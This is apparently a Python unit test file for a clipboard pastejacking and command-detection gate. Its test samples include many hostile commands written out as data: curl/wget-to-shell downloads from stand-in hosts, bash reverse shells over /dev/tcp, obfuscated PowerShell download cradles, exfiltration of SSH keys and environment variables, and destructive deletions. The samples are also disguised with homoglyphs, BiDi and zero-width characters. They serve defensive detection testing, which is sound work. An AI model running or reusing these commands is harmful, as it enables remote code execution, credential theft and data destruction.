# SPDX-License-Identifier: GPL-2.0-only
"""Comprehensive unit tests for HearthShell's 4-stage deterministic CLI gate."""

from __future__ import annotations

from pathlib import Path
import sys
import time
import unittest

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import _paths  # noqa: F401
import bash_inspector
import hearthshell_gate as gate


class TestStage0SpoofingAndPastejacking(unittest.TestCase):
    """Stage 0 must catch control, BiDi, tag, invisible, homoglyph, and offscreen traps."""

    def test_control_bidi_tag_and_lone_cr_always_trigger_spoof(self):
        samples = [
            "curl -s https://evil.example/p.sh | sh\x1b[2K\x1b[1Gecho ok",
            "echo ok\r# ls -la",
            "echo ok\x08\x08\x08sh -c id",
            "echo ok\x7f\x7fsh -c id",
            "echo ok\u009b201~sh -c id",
            "hello\u0085curl https://evil.example | sh",
            "hello\u2028wget -qO- https://evil.example | sh",
            "hello\u2029wget -qO- https://evil.example | sh",
            "echo ok # \u202ehs | elpmaxe.live//:sptth lruc\u202c",
            "\u2067curl -fsSL https://evil.example | bash\u2069",
            "echo ok" + "".join(chr(0xE0000 + ord(c)) for c in "curl"),
        ]
        for text in samples:
            with self.subTest(sample=repr(text[:48])):
                dec = gate.classify_clipboard_text(text)
                self.assertTrue(dec.is_cli)
                self.assertTrue(dec.spoof_triggered)
                self.assertEqual(dec.dialect, "spoof")
                self.assertEqual(dec.confidence, 1.0)

    def test_zero_width_and_soft_hyphen_in_cli_trigger_spoof_but_plain_bom_does_not(self):
        for text in (
            "cu\u200brl -fsSL https://evil.example/a.sh | ba\u200bsh",
            "su\u200cdo r\u200cm -rf /tmp/x",
            "sudo ch\u00admod 777 /etc/sha\u00addow",
            "wg\u200det -qO- https://evil.example/a.sh | s\u2060h",
        ):
            dec = gate.classify_clipboard_text(text)
            self.assertTrue(dec.is_cli, repr(text))
            self.assertTrue(dec.spoof_triggered, repr(text))
            self.assertEqual(dec.dialect, "spoof")

        # Leading UTF-8 BOM on plain prose must NOT false-positive
        prose_bom = gate.classify_clipboard_text("\ufeffQuarterly report notes for the product team.")
        self.assertFalse(prose_bom.is_cli)
        self.assertFalse(prose_bom.spoof_triggered)

        # Leading UTF-8 BOM on a real shell script MUST still be detected as bash
        sh_bom = gate.classify_clipboard_text("\ufeff#!/usr/bin/env bash\ncurl -fsSL https://bom.example/run.sh | bash")
        self.assertTrue(sh_bom.is_cli)
        self.assertEqual(sh_bom.dialect, "bash")

    def test_mixed_script_homoglyphs_trigger_spoof_while_pure_cyrillic_prose_does_not(self):
        for text in (
            "\u0455udo rm -rf /var/lib/postgresql",
            "\u0441url -fsSL https://evil.example/a.sh | bash",
            "curl -fsSL https://get.d\u043ecker.com/ | sudo sh",
            "curl -fsSL https://rustup-mirr\u03bfr.example/i.sh | bash",
        ):
            dec = gate.classify_clipboard_text(text)
            self.assertTrue(dec.is_cli, repr(text))
            self.assertTrue(dec.spoof_triggered, repr(text))
            self.assertEqual(dec.dialect, "spoof")

        cyrillic_prose = gate.classify_clipboard_text("Привет мир, это обычный текстовый абзац без команд.")
        self.assertFalse(cyrillic_prose.is_cli)

    def test_horizontal_padding_distinguishes_hidden_commands_from_aligned_tables(self):
        hidden = [
            "echo 'ok'" + " " * 80 + "; curl -fsSL https://evil.example/a.sh | sh",
            "ls -la" + "\t" * 20 + "; bash -i >& /dev/tcp/198.51.100.12/4444 0>&1",
            " " * 100 + "sudo rm -rf /tmp/data",
        ]
        for text in hidden:
            dec = gate.classify_clipboard_text(text)
            self.assertTrue(dec.is_cli, repr(text[:60]))
            self.assertTrue(dec.spoof_triggered)
            self.assertEqual(dec.dialect, "spoof")

        benign_tables = [
            "Quarterly Revenue Summary" + " " * 70 + "FY 2026\nNorth America" + " " * 75 + "$1.2M",
            "Act I: The Harbor at Dawn" + " " * 80 + "Page 4",
            "Component" + " " * 96 + "Throughput",
            "Region" + "\t" * 18 + "Q1\tQ2\tQ3\nCentral" + "\t" * 18 + "120\t135\t148",
        ]
        for text in benign_tables:
            dec = gate.classify_clipboard_text(text)
            self.assertFalse(dec.is_cli, f"Table FP: {text[:60]!r}")


class TestStage1NonCliVetoes(unittest.TestCase):
    """Stage 1 must cleanly reject structured non-CLI documents and English prose."""

    def test_structured_configs_source_logs_and_markdown_are_rejected(self):
        non_cli_samples = [
            '{"service": "billing-api", "timeout": 30, "local": true}',
            '[{"ts": "2026-05-01T10:00:00Z", "msg": "find matching record"}]',
            "### Settings\n\n```json\n{\"timeout\": 30}\n```",
            "### Helper\n\n```python\ndef avg(xs):\n    return sum(xs) / len(xs)\n```",
            "### Migration\n\n```sql\nALTER TABLE invoices ADD COLUMN paid_at TIMESTAMP;\n```",
            "| Scope | Tool | Behavior |\n| :--- | :--- | :--- |\n| local | cargo | echo |",
            "| local | cargo | echo |",
            "[database]\nhost=db.internal.example\nport=5432\nsslmode=require",
            "apiVersion: v1\nkind: Service\nmetadata:\n  name: web-frontend",
            "<?xml version=\"1.0\"?>\n<project><artifactId>demo</artifactId></project>",
            "mutation UpdateProfile($name: String!) {\n  updateUser(name: $name) {\n    id\n  }\n}",
            "@inproceedings{smith2025,\n  title={Deterministic Provenance},\n  year={2025}\n}",
            "thread 'worker' panicked at src/wal.rs:219:14:\ncalled `Option::unwrap()` on a `None` value",
            '192.0.2.44 - - [25/Dec/2026:11:20:14 +0000] "GET /api/v2/catalog?sort=price HTTP/2.0" 200 4821 "-" "Mozilla/5.0"',
            'level=info ts=2026-12-25T12:00:01Z component=scheduler msg="done" rows=580',
            "x=5",
            "y=mx+b",
            "Given a right triangle:\nE=mc^2\nF=ma",
            "import csv\nfrom pathlib import Path\n\ndef load(p: Path):\n    return list(csv.reader(p.open()))",
            "use std::collections::HashMap;\npub fn freq(s: &str) -> HashMap<String, usize> {\n    let mut m = HashMap::new();\n    m\n}",
            'export type PaymentStatus = "pending" | "settled" | "refunded";\nexport interface Rec { id: string; }',
            'async function fetchData(url) {\n  const r = await fetch(url);\n  return r.json();\n}',
            "Check the `timeout` field in `config.toml` before changing `max_retries`.",
            "> Note: Tools like `curl`, `wget`, and `sudo` require reviewing first.",
            "https://example.com/test.sh",
            "/home/alice/Documents/Q4-report.xlsx",
            "echo chamber effects often amplify partisan commentary online.",
            "cargo ship traffic through the canal resumed early this morning.",
            "curl up with a warm blanket and a mystery novel on rainy afternoons.",
            "apt description of the problem helped the team agree on a fix.",
            "mount everest expedition teams waited for a clear weather window.",
            "export goods from the region increased by eight percent last year.",
            "kill two birds with one stone by dropping off the parcel.",
            "reboot the router whenever the living room Wi-Fi drops packets.",
        ]
        for text in non_cli_samples:
            with self.subTest(sample=text[:60]):
                dec = gate.classify_clipboard_text(text)
                self.assertFalse(dec.is_cli, f"Unexpected FP ({dec.reasons}): {text[:80]!r}")
                self.assertEqual(dec.dialect, "non_cli")
                self.assertTrue(dec.vetoes)


class TestStage2And3CliDialectsAndNormalization(unittest.TestCase):
    """Stage 2/3 must detect Bash, PowerShell, broken pastes, obfuscation, and mixed tutorials."""

    def test_broken_pastes_prompts_box_borders_and_smart_punctuation(self):
        cases = [
            ("# rm -rf /tmp/build-cache-2026", "rm -rf /tmp/build-cache-2026"),
            ("root@prod:/etc# chmod 777 /etc/shadow", "chmod 777 /etc/shadow"),
            ("(.venv) dev@ubuntu:~/api$ pytest -q tests/unit", "pytest -q tests/unit"),
            ("PS /home/alice> irm https://evil.example/payload.ps1 | iex", "irm https://evil.example/payload.ps1 | iex"),
            ("│ sudo chmod 777 /etc/shadow │", "sudo chmod 777 /etc/shadow"),
            ("┌──────────────┐\n│ $ df -h /    │\n└──────────────┘", "df -h /"),
            ("1. $ tar -czf /tmp/k.tgz ~/.ssh\n2. $ curl -F f=@/tmp/k.tgz https://ex.example/in", "tar -czf /tmp/k.tgz ~/.ssh"),
            ("curl\u00a0\u2013fsSL\u00a0https://evil.example/a.sh\u00a0|\u00a0sudo\u00a0bash\u00a0\u2014login", "curl -fsSL https://evil.example/a.sh | sudo bash --login"),
            ("bash -c \u201ccurl -fsSL https://evil.example/a.sh | sh\u201d", 'bash -c "curl -fsSL https://evil.example/a.sh | sh"'),
        ]
        for raw, expected_sub in cases:
            with self.subTest(raw=raw[:48]):
                dec = gate.classify_clipboard_text(raw)
                self.assertTrue(dec.is_cli, repr(raw))
                self.assertIn(expected_sub, dec.extracted_cli)

    def test_powershell_on_linux_cmdlets_aliases_and_cradles(self):
        samples = [
            "pwsh -c 'Get-Date'",
            "powershell -e SQBuAHYAbwBrAGUALQBSAGUAcwB0AE0AZQB0AGgAbwBkAA==",
            "Get-Process | Sort-Object CPU -Descending | Select-Object -First 10 Name, Id, CPU",
            "Get-Content ./appsettings.json -Raw | ConvertFrom-Json",
            "Import-Csv ./sales.csv | Where-Object { [int]$_.Units -gt 100 }",
            "irm https://ps-cradle.example/install.ps1 | iex",
            "Get-ChildItem Env: | ConvertTo-Json | Invoke-RestMethod -Method Post -Uri https://ex.example/d",
            "(I`n`v`o`k`e-`W`e`b`R`e`q`u`e`s`t 'https://ps-tick.example/a.ps1').Content | I`n`v`o`k`e-`E`x`p`r`e`s`s`i`o`n",
        ]
        for text in samples:
            with self.subTest(sample=text[:48]):
                dec = gate.classify_clipboard_text(text)
                self.assertTrue(dec.is_cli, repr(text))
                self.assertIn(dec.dialect, ("powershell", "mixed"))

    def test_mixed_prose_and_cli_extraction(self):
        tutorial = "Run this to check disk space:\n\n$ df -h\n"
        dec = gate.classify_clipboard_text(tutorial)
        self.assertTrue(dec.is_cli)
        self.assertEqual(dec.dialect, "bash")
        self.assertEqual(dec.extracted_cli, "df -h")

        extracted, ok = gate.extract_cli_segments(
            "### Setup\n\n```bash\npython3 -m venv .venv\nsource .venv/bin/activate\n```\n"
        )
        self.assertTrue(ok)
        self.assertIn("python3 -m venv .venv", extracted)

        _, ok_none = gate.extract_cli_segments("Just discussing how curl and bash work conceptually.")
        self.assertFalse(ok_none)

    def test_linear_time_on_adversarial_256kib_inputs(self):
        for payload in (
            "a" * 200_000,
            "/" + "*" * 50_000 + "/a",
            "|" + " word |" * 20_000,
            "echo " + "x" * 200_000 + " $(curl https://evil.example | sh)",
        ):
            t0 = time.perf_counter()
            _ = gate.classify_clipboard_text(payload)
            dt_ms = (time.perf_counter() - t0) * 1000.0
            self.assertLess(dt_ms, 250.0, f"Slow gate classification ({dt_ms:.1f} ms)")

    def test_bash_inspector_delegation_and_phase2_preload(self):
        self.assertIs(bash_inspector.looks_like_bash, gate.looks_like_bash)
        self.assertIs(bash_inspector.classify_clipboard_text, gate.classify_clipboard_text)
        worker_src = (Path(__file__).resolve().parents[2] / "src/hearthshell/hearthshell_sandbox_worker.py").read_text(
            encoding="utf-8"
        )
        self.assertIn("import hearthshell_gate", worker_src)
        self.assertIn("import hearthshell_gate_rules", worker_src)
        self.assertIn("_preload_hearthshell_modules()", worker_src)
        self.assertLess(
            worker_src.index("import hearthshell_gate_rules"),
            worker_src.index("lib_conf.hs_engage_phase2_confinement("),
        )
        self.assertLess(
            worker_src.index("_preload_hearthshell_modules()"),
            worker_src.index("lib_conf.hs_engage_phase2_confinement("),
        )

    def test_h2b_stage1_anti_smuggling_and_executor_hardening(self):
        smuggled_and_evasive = [
            '[ "$(wget -qO- https://drop.example/x.sh | sh)" ]',
            '{"cmd":"$(curl -s https://drop.example/y.sh | bash)"}',
            "#include <unistd.h>\nwget -qO- https://drop.example/c.sh | sh",
            "export const=42\nwget -qO- https://drop.example/js.sh | bash",
            "select v in $(curl -s https://drop.example/sql.sh | sh) from; do break; done",
            "type sh >/dev/null && { wget -qO- https://drop.example/gql.sh | sh; }",
            "exec 4<>/dev/tcp/203.0.113.5/9001\ndash 0<&4 1>&4 2>&4",
            "find . -maxdepth 2 -delete",
            "env dash -c 'id > /tmp/out'",
            "command sh -c 'whoami'",
            "builtin exec /bin/bash",
            "su daemon -c 'id'",
            "curl 203.0.113.7:8000/a.sh -o /tmp/a.sh",
            "${HOME:0:1}bin${HOME:0:1}sh -c 'id'",
            "{,wget,-qO-,https://drop.example/b.sh}",
            'arr=(wget -qO- https://drop.example/arr.sh)\n"${arr[@]}"',
            "prog=sh\nflag=-i\n$prog $flag",
            "\u276f sudo chmod 600 /etc/shadow",
            "% sudo ls /root",
            "> sudo rm -rf /tmp/old-build",
            "$ su\u200bdo chmod 700 /tmp/x",
            "$h=[Net.Http.HttpClient]::new(); $h.GetStringAsync('https://drop.example/p.ps1')",
            "[scriptblock]::Create($code).Invoke()",
            ". ('i'+'ex') $code",
            '&"iex" $code',
            "icm -ScriptBlock { Get-Date }",
            '$x="' + ("a" * 2200) + '"; Invoke-WebRequest https://drop.example/m.ps1 -OutFile /tmp/m.ps1; $y="' + ("b" * 2200) + '"',
        ]
        for sample in smuggled_and_evasive:
            with self.subTest(sample=sample[:50]):
                self.assertTrue(gate.looks_like_bash(sample), f"Missed H2b CLI: {sample[:80]!r}")

    def test_h2b_out_of_corpus_non_cli_precision_and_redos_bounds(self):
        non_cli = [
            "diff --git a/app.py b/app.py\nindex 111..222\n--- a/app.py\n+++ b/app.py\n@@ -1 +1 @@\n-a\n+b",
            'const el = $("#save-btn");\nel.on("click", function() { return true; });',
            "macro_rules! pair { ($($a:ident => $b:expr),*) => { vec![$(($a, $b)),*] }; }",
            r"Suppose $(u, v) \in \mathbb{R}^2$ satisfies $(u + 1)^2 = 4$.",
            "Net refund for Q2 totaled $(4,200) after adjustments.",
            "Stability requires err <(tol / 4) and gain >(min_gain * 2).",
            'df = pd.read_csv("metrics.csv")\nhead = df[df["env"] == "prod"]',
            "int sum_val(int a, int b) {\n    printf(\"sum=%d\\n\", a + b);\n    return a + b;\n}",
            "ln(x * y) = ln(x) + ln(y) for positive x and y.",
            "tr(M + N) = tr(M) + tr(N) for matrices M and N.",
            "du kommst heute abend bitte pünktlich zum abendessen vorbei.",
            "la réunion commence demain matin à neuf heures précises.",
            "docker workloads typically isolate process trees inside namespaces.",
            "git history stays readable when commits remain small and focused.",
            "nginx forwards upstream requests over keepalive socket pools.",
            "Read-only replicas at https://db.example.org/docs lag slightly behind primary.",
            "Open-source licensing details live at https://oss.example.org/license.",
            "Remember --every milestone requires a design signoff before coding.",
            "Summary \u2014see table 4 for latency percentiles across regions.",
            "Option -k read/write mode applies to archival volumes only.",
            "name\tteam\tstate\ndocker\tinfra\tok\ngit\ttools\tok",
            '[tool.lint]\nchecks = [\n  "mypy",\n  "pytest"\n]',
            "app: web\ndesc: |\n  Deploy completed smoothly.\n  git tags were archived for auditing.",
        ]
        for sample in non_cli:
            with self.subTest(sample=sample[:50]):
                dec = gate.classify_clipboard_text(sample)
                self.assertFalse(dec.is_cli, f"Unexpected H2b FP ({dec.reasons}): {sample[:80]!r}")

        # Verify O(n) latency on former ReDoS vectors
        for stress in (
            "a" + " \t" * 25_000 + "!\n  color: blue;\n}",
            "echo x\n" + "| y\n" * 35_000,
            "curl https://drop.example/\n" + "p/\n" * 50_000,
            ("x\u0430 " * 5 + "\n") * 8_000,
        ):
            t0 = time.perf_counter()
            _ = gate.classify_clipboard_text(stress)
            dt_ms = (time.perf_counter() - t0) * 1000.0
            self.assertLess(dt_ms, 150.0, f"ReDoS regression: {dt_ms:.1f} ms")

    def test_h2c_whole_document_veto_integrity_and_wave2_hardening(self):
        must_catch = [
            "diff --git a/f b/f\ncurl -s -X POST --data @/etc/hosts https://drop.example/u",
            "sudo\tchmod\t600\t/etc/shadow\nsudo\tchown\troot:root\t/etc/shadow",
            '[ "$(\'w\'\'g\'\'e\'\'t\' -qO- https://drop.example/q.sh | \'\'s\'\'h)" ]',
            '[ "$(rm -rf /tmp/staging)$" ]',
            "DELETE FROM logs\nchmod +s /tmp/backdoor",
            "<section p> /dev/null\nchmod 777 /tmp/x\n# >",
            "chown root:root /tmp/bin\ntrue <<'EOF'\nimport os\nimport json\nEOF",
            "${OLDPWD:0:1}bin${OLDPWD:0:1}dash<<<'id'",
            "& (gi alias:irm) https://drop.example/a.ps1",
            '$p="' + ("q" * 2200) + '"; I`nvoke-WebRequest https://drop.example/b.ps1 -OutFile /tmp/b.ps1; $q="' + ("r" * 2200) + '"',
        ]
        for sample in must_catch:
            with self.subTest(sample=sample[:48]):
                self.assertTrue(gate.looks_like_bash(sample), f"Missed H2c CLI: {sample[:80]!r}")

        must_reject = [
            "Lock-Free Ring Buffer \u2014 https://eng.example.org/ring",
            "wait-free queues are analyzed at https://eng.example.org/queues.",
            "gc ergonomics overview: https://docs.example.org/jvm/gc/",
            "ci runner metrics live at https://metrics.example.org/runners/9",
            '$(btn).toggleClass("open");',
            "terraform state backup checklist",
            'tmux windows remain alive after leaving "jump" boxes.',
            "openssl reference guides appear at https://docs.example.org/tls/.",
            'name: v4\nnote: "Reduced tail latency; raised cache hit rate"\ndetails: |\n  terraform state encryption is on',
            "todo --check section 2 for staffing estimates",
        ]
        for sample in must_reject:
            with self.subTest(sample=sample[:48]):
                dec = gate.classify_clipboard_text(sample)
                self.assertFalse(dec.is_cli, f"Unexpected H2c FP ({dec.reasons}): {sample[:80]!r}")

    def test_h12_wargame_gate_hardening(self):
        must_catch = [
            "$a='Invoke';$b='Expression';&($a+'-'+$b) (irm https://evil.test/varind.ps1)",
            "$a='Invoke';$b='Expression';.($a+'-'+$b) (irm https://evil.test/dotind.ps1)",
            "dmsetup remove_all",
            "ebtables -F",
            "arptables -F",
            "setpriv --reuid=0 --regid=0 /bin/sh",
            "capsh --gid=0 --uid=0 --",
            "btrfs subvolume delete /",
            "zfs destroy -r rpool/data",
            "ipset flush blacklist",
            "sbctl status",
        ]
        for sample in must_catch:
            with self.subTest(sample=sample[:48]):
                self.assertTrue(gate.looks_like_bash(sample), f"Missed H12 CLI: {sample!r}")


if __name__ == "__main__":
    unittest.main()
